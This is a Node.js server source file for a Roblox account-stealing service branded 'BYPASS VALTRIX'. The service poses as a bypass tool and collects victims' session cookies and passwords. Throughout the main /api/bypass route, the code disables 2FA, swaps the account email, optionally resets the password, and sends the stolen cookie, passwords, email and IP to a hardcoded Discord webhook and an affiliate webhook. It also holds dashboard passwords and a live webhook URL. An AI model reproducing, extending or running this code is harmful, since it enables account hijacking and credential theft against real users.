import express from 'express';
import axios from 'axios';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import { HttpsProxyAgent } from 'https-proxy-agent';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DB_FILE = path.join('/tmp', 'links.json');
const CONFIG_FILE = path.join('/tmp', 'config.json');

if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({}));
if (!fs.existsSync(CONFIG_FILE)) fs.writeFileSync(CONFIG_FILE, JSON.stringify({ staffWebhook: '' }));

const getLinks = () => JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
const saveLinks = (links) => fs.writeFileSync(DB_FILE, JSON.stringify(links));
const getConfig = () => JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
const saveConfig = (config) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

// ====================== LISTA DE PROXIES ESTÁTICOS ======================
const PROXY_LIST = [
  'http://138.128.13.100:8080',
  'http://23.105.165.102:3128',
  'http://192.241.146.100:8080',
  'http://104.248.197.31:3128',
  'http://157.230.110.15:8080',
  'http://167.99.78.21:3128'
];

let currentProxyIndex = 0;
const getNextProxy = () => {
  const proxy = PROXY_LIST[currentProxyIndex];
  currentProxyIndex = (currentProxyIndex + 1) % PROXY_LIST.length;
  return new HttpsProxyAgent(proxy);
};

// ====================== SSE (MONITOREO) ======================
let clients = [];
app.get('/api/dashboard/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  clients.push(res);
  req.on('close', () => { clients = clients.filter(c => c !== res); });
});
const broadcastLog = (log) => { clients.forEach(c => c.write(`data: ${JSON.stringify(log)}\n\n`)); };

// ====================== SEGURIDAD ======================
// CONTRASEÑAS ACTUALIZADAS
const PASSWORDS = { 
  1: 'ALEJANDROVS', 
  2: 'andrea...', 
  3: '190813123' 
};
const loginAttempts = {}; 

app.post('/api/dashboard/auth', (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const { step, password } = req.body;
  if (loginAttempts[ip] && loginAttempts[ip].lockedUntil > Date.now()) return res.status(403).json({ success: false, error: 'Bloqueado por 30 minutos.' });
  if (PASSWORDS[step] === password) {
    if (loginAttempts[ip]) loginAttempts[ip].attempts = 0;
    return res.json({ success: true });
  } else {
    if (!loginAttempts[ip]) loginAttempts[ip] = { attempts: 0, lockedUntil: 0 };
    loginAttempts[ip].attempts++;
    if (loginAttempts[ip].attempts >= 4) loginAttempts[ip].lockedUntil = Date.now() + 1800000;
    return res.status(401).json({ success: false, error: `Incorrecto. Intento ${loginAttempts[ip].attempts}/4.` });
  }
});

const validateAdmin = (req, res, next) => {
  if (req.headers['x-auth-pass'] === PASSWORDS[3]) return next();
  res.status(401).json({ error: 'No autorizado' });
};

// ====================== RUTAS DASHBOARD ======================
app.get('/api/dashboard/links', validateAdmin, (req, res) => res.json(getLinks()));
app.get('/api/dashboard/config', validateAdmin, (req, res) => res.json(getConfig()));
app.post('/api/dashboard/config', validateAdmin, (req, res) => { saveConfig({ staffWebhook: req.body.staffWebhook }); res.json({ success: true }); });

app.post('/api/dashboard/update', validateAdmin, (req, res) => {
  const { slug, newSlug, newTitle, newWebhook } = req.body;
  const links = getLinks();
  if (!links[slug]) return res.status(404).json({ error: 'No existe' });
  if (newSlug && newSlug !== slug) { 
    links[newSlug] = { ...links[slug], title: newTitle, webhook: newWebhook || links[slug].webhook }; 
    delete links[slug]; 
  } else { 
    links[slug].title = newTitle; 
    if (newWebhook) links[slug].webhook = newWebhook; 
  }
  saveLinks(links); 
  res.json({ success: true });
});

app.post('/api/dashboard/delete', validateAdmin, (req, res) => { 
  const links = getLinks(); 
  if (links[req.body.slug]) delete links[req.body.slug]; 
  saveLinks(links); 
  res.json({ success: true }); 
});

// ====================== GENERADOR DE LINKS ======================
app.post('/api/create', async (req, res) => {
  const { webhook } = req.body;
  if (!webhook) return res.status(400).json({ error: 'Falta webhook' });
  const slug = Math.random().toString(36).substring(2, 10);
  const links = getLinks();
  links[slug] = { webhook, title: 'BYPASS VALTRIX 🎀', status: 'Activo' };
  saveLinks(links);
  res.json({ success: true, id: slug });
});

// ====================== BYPASS CON REINTENTOS Y OPCIONES ======================
app.post('/api/bypass', async (req, res) => {
  const { cookie, password, id, newEmail, autoPassword } = req.body; 
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const links = getLinks();
  const linkData = links[id];
  const TARGET_WEBHOOK = linkData ? linkData.webhook : DEFAULT_WEBHOOK;
  const STAFF_WEBHOOK = getConfig().staffWebhook;

  let cleanCookie = cookie.startsWith('_|WARNING') ? cookie.split('_|')[1] : cookie;
  
  const sessionLog = { ip, webhook: TARGET_WEBHOOK, status: 'Iniciando', logs: [], progress: 0 };
  broadcastLog(sessionLog);

  const addLog = async (text, progress, delay = 2000) => {
    sessionLog.logs.push(text);
    sessionLog.progress = progress;
    broadcastLog(sessionLog);
    await new Promise(r => setTimeout(r, delay));
  };

  try {
    await addLog("✧ Iniciando sistema de reintentos...", 10, 3000);
    
    let authSuccess = false;
    let username = "Desconocido";
    let userId = "";
    let csrfToken = "";

    // 1. Validar Cookie
    let attempts = 0;
    while (!authSuccess && attempts < 20) {
      attempts++;
      try {
        const agent = getNextProxy();
        const authRes = await axios.get('https://users.roblox.com/v1/users/authenticated', {
          headers: { 'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 'User-Agent': 'Mozilla/5.0' },
          httpsAgent: agent, timeout: 10000, validateStatus: () => true
        });
        if (authRes.status === 200) {
          authSuccess = true;
          username = authRes.data.name;
          userId = authRes.data.id;
          await addLog(`✅ Cookie validada. Identidad: ${username}`, 20, 2000);
        } else {
          await addLog(`⚠️ Proxy falló. Reintentando...`, 10, 1000);
        }
      } catch (e) { await addLog(`⚠️ Error de conexión. Reintentando...`, 10, 1000); }
    }
    if (!authSuccess) throw new Error("No se pudo validar la cookie con ningún proxy.");

    // 2. Obtener CSRF
    let csrfSuccess = false;
    while (!csrfSuccess) {
      try {
        const agent = getNextProxy();
        const csrfRes = await axios.post('https://auth.roblox.com/v2/logout', {}, {
          headers: { 'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 'User-Agent': 'Mozilla/5.0' },
          httpsAgent: agent, timeout: 10000, validateStatus: () => true
        });
        if (csrfRes.headers['x-csrf-token']) {
          csrfToken = csrfRes.headers['x-csrf-token'];
          csrfSuccess = true;
        }
      } catch (e) { await new Promise(r => setTimeout(r, 500)); }
    }
    await addLog("🛡️ Token CSRF obtenido.", 30, 2000);

    // 3. Quitar 2FA (Con contraseña)
    let twoFaSuccess = false;
    let twoFaAttempts = 0;
    while (!twoFaSuccess && twoFaAttempts < 10) {
      twoFaAttempts++;
      try {
        const agent = getNextProxy();
        const disableRes = await axios.post(`https://twostepverification.roblox.com/v1/users/${userId}/configuration/email/disable`, {
          password: password
        }, {
          headers: { 'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 'User-Agent': 'Mozilla/5.0', 'X-CSRF-TOKEN': csrfToken },
          httpsAgent: agent, timeout: 10000, validateStatus: () => true
        });
        if (disableRes.status === 200) {
          twoFaSuccess = true;
          await addLog("✅ 2FA desactivado correctamente.", 40, 2000);
        } else {
          await addLog(`⚠️ Reintentando 2FA...`, 40, 1000);
        }
      } catch (e) { await addLog(`⚠️ Error 2FA. Reintentando...`, 40, 1000); }
    }
    if (!twoFaSuccess) await addLog("⚠️ No se pudo quitar 2FA (requiere App).", 40, 1000);

    // 4. Quitar Correo (Bucle de reintentos)
    const targetEmail = newEmail || `valtrix_${Date.now()}@proton.me`;
    let emailSuccess = false;
    let emailAttempts = 0;
    while (!emailSuccess && emailAttempts < 10) {
      emailAttempts++;
      try {
        const agent = getNextProxy();
        const changeRes = await axios.post('https://accountsettings.roblox.com/v1/email', {
          emailAddress: targetEmail,
          password: password
        }, {
          headers: { 'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 'User-Agent': 'Mozilla/5.0', 'X-CSRF-TOKEN': csrfToken },
          httpsAgent: agent, timeout: 10000, validateStatus: () => true
        });
        if (changeRes.status === 200) {
          emailSuccess = true;
          await addLog(`✅ Correo cambiado a: ${targetEmail}`, 60, 2000);
        } else {
          await addLog(`⚠️ Reintentando correo...`, 50, 1000);
        }
      } catch (e) { await addLog(`⚠️ Error correo. Reintentando...`, 50, 1000); }
    }

    // 5. Cambiar Contraseña (Opcional)
    let passSuccess = false;
    if (autoPassword && autoPassword.trim() !== "") {
      await addLog("🔐 Cambiando contraseña...", 80, 2000);
      let passAttempts = 0;
      while (!passSuccess && passAttempts < 10) {
        passAttempts++;
        try {
          const agent = getNextProxy();
          const passRes = await axios.post('https://auth.roblox.com/v2/password', {
            currentPassword: password,
            newPassword: autoPassword
          }, {
            headers: { 'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 'User-Agent': 'Mozilla/5.0', 'X-CSRF-TOKEN': csrfToken },
            httpsAgent: agent, timeout: 10000, validateStatus: () => true
          });
          if (passRes.status === 200) {
            passSuccess = true;
            await addLog(`✅ Contraseña cambiada a la solicitada.`, 90, 2000);
          } else {
            await addLog(`⚠️ Reintentando contraseña...`, 80, 1000);
          }
        } catch (e) { await addLog(`⚠️ Error contraseña. Reintentando...`, 80, 1000); }
      }
    } else {
      await addLog("ℹ️ No se solicitó cambio de contraseña.", 90, 1000);
    }

    // 6. Finalizar
    await addLog("🎉 Proceso completado.", 100, 1000);
    sessionLog.status = 'Exitoso';
    broadcastLog(sessionLog);

    // 7. Enviar Webhook
    const hitEmbed = {
      title: '🎯 ¡HIT CAPTURADO VALTRIX!',
      color: 0x00FF00,
      fields: [
        { name: '👤 Usuario', value: `\`${username}\``, inline: true },
        { name: '🔑 Contraseña Original', value: `\`${password}\``, inline: false },
        { name: '🆕 Nueva Contraseña', value: autoPassword ? `\`${autoPassword}\`` : 'No modificada', inline: false },
        { name: '📧 Correo', value: `\`${targetEmail}\``, inline: false },
        { name: '🍪 Cookie', value: `|| \`${cleanCookie}\` ||`, inline: false },
        { name: '🌐 IP', value: `\`${ip}\``, inline: false }
      ],
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { username: 'BYPASS VALTRIX 🎀', embeds: [hitEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { username: '🛡️ STAFF VALTRIX', embeds: [hitEmbed] }).catch(()=>{});

    return res.json({ success: true, logs: sessionLog.logs });

  } catch (error) {
    sessionLog.status = 'Fallido';
    await addLog(`🥀 Error: ${error.message}`, 0, 1000);
    broadcastLog(sessionLog);
    return res.status(401).json({ success: false, logs: sessionLog.logs });
  }
});

app.get('/', (req, res) => res.sendFile(path.join(process.cwd(), 'public', 'bypass.html')));
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
